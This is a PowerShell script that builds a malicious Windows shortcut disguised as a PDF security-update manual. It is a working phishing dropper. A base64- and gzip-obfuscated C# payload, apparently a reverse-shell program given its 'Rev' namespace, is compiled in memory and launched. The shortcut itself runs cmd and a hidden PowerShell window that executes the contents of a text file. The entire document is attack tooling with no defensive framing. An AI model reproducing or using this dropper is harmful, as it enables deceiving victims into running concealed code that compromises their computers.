
$LnkName = "System_Security_Update.pdf.lnk"
$OutPath = "C:\Users\Nestor\VSCodePython\88.pdf.lnk"


$Payload = @"
Write-Host "---" -ForegroundColor Gray
$compressed = "H4sIAAAAAAAEAKWVUWvbMBDH3wv5DoefHDa0ZWxlW+mgbM4IrMlIMvow9qDKF0fUtox0bhJCvvsky2mN18QJuxeRO+l3f53/IqWReQKzjSHMrnoXZeMnGyOxmRIPSKZdmuOa2rnRpJ35JnmSK0NSOEDvIucZmoILhCk+whZ6F2CjKO9TKUCk3Bj4qVWiefZUbGwwxC0JHpWM4ZbLPDSkbbPff4DrxPRh+3zCBelNO+XCCwznoviaSszJ9q2Wa8hxBU/pMBh8escGlx/Zh0s2eDsIXsN7G/1/2rS4M9Jo5Ru/XNd09h3JV8LDBBd+0xR5jBq0X7yyZiX0+P5VF+hOS7KElV+aIF/Zg+y4b0pSw7Q0S7uNdImwO0JfLWWKodt29DbV1qoRq/qFwRcIjql24b8qiCy2SvwImLv2D5lj2HVYLqC2BRuZcZmmEx1lBW1Ci7OTv7e8hw7EAd+0wxpVoDVsUY+1/t2p0EXBZsQ1jfKFYkM7ybF9FxYTWJEM1xicibjRSZlZlxnHeCMggFdufGdSfhmcLTFNozWKkpyeBU8NnkmZYiw1Cut2nsdcx5OSipJqT/0nK9Ja6bNRJ32R2nRqr7Y627hA5cC5ivI47NvpPpcrTc3qScLuuKSh0tFaniav+Yiqd+CFdh3dgeAklhBGa4EFSZVD94N9sV9Q3fNzZS1kt9boPMHO9ofLB0ovpFup/ZW2zcKu/rNw6+4vF350rNIGAAA="

$data = [Convert]::FromBase64String($compressed)
$ms = New-Object System.IO.MemoryStream($data, $false)
$cs = New-Object System.IO.Compression.GZipStream($ms, [System.IO.Compression.CompressionMode]::Decompress)
$sr = New-Object System.IO.StreamReader($cs)
$code = $sr.ReadToEnd()


Add-Type -TypeDefinition $code -Language CSharp


[Rev.Program]::Main($null)
"@


$Bytes = [System.Text.Encoding]::Unicode.GetBytes($Payload)
$EncodedPayload = [Convert]::ToBase64String($Bytes)


$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($OutPath)

$Shortcut.TargetPath = "C:\Windows\System32\cmd.exe"


$Shortcut.Arguments = '/c "for %i in (data.txt) do powershell -nop -w h -c IEX(gc ''%~fi'' -raw)"'
$Shortcut.WorkingDirectory = "" 

$Shortcut.IconLocation = "shell32.dll, 70" 
$Shortcut.Description = "Security Update Manual"

$Shortcut.Save()

Write-Host "---" -ForegroundColor Gray
Write-Host "Done! LNK file created: $OutPath" -ForegroundColor Green
Write-Host "Payload encoded (Base64 length): $($EncodedPayload.Length)" -ForegroundColor Yellow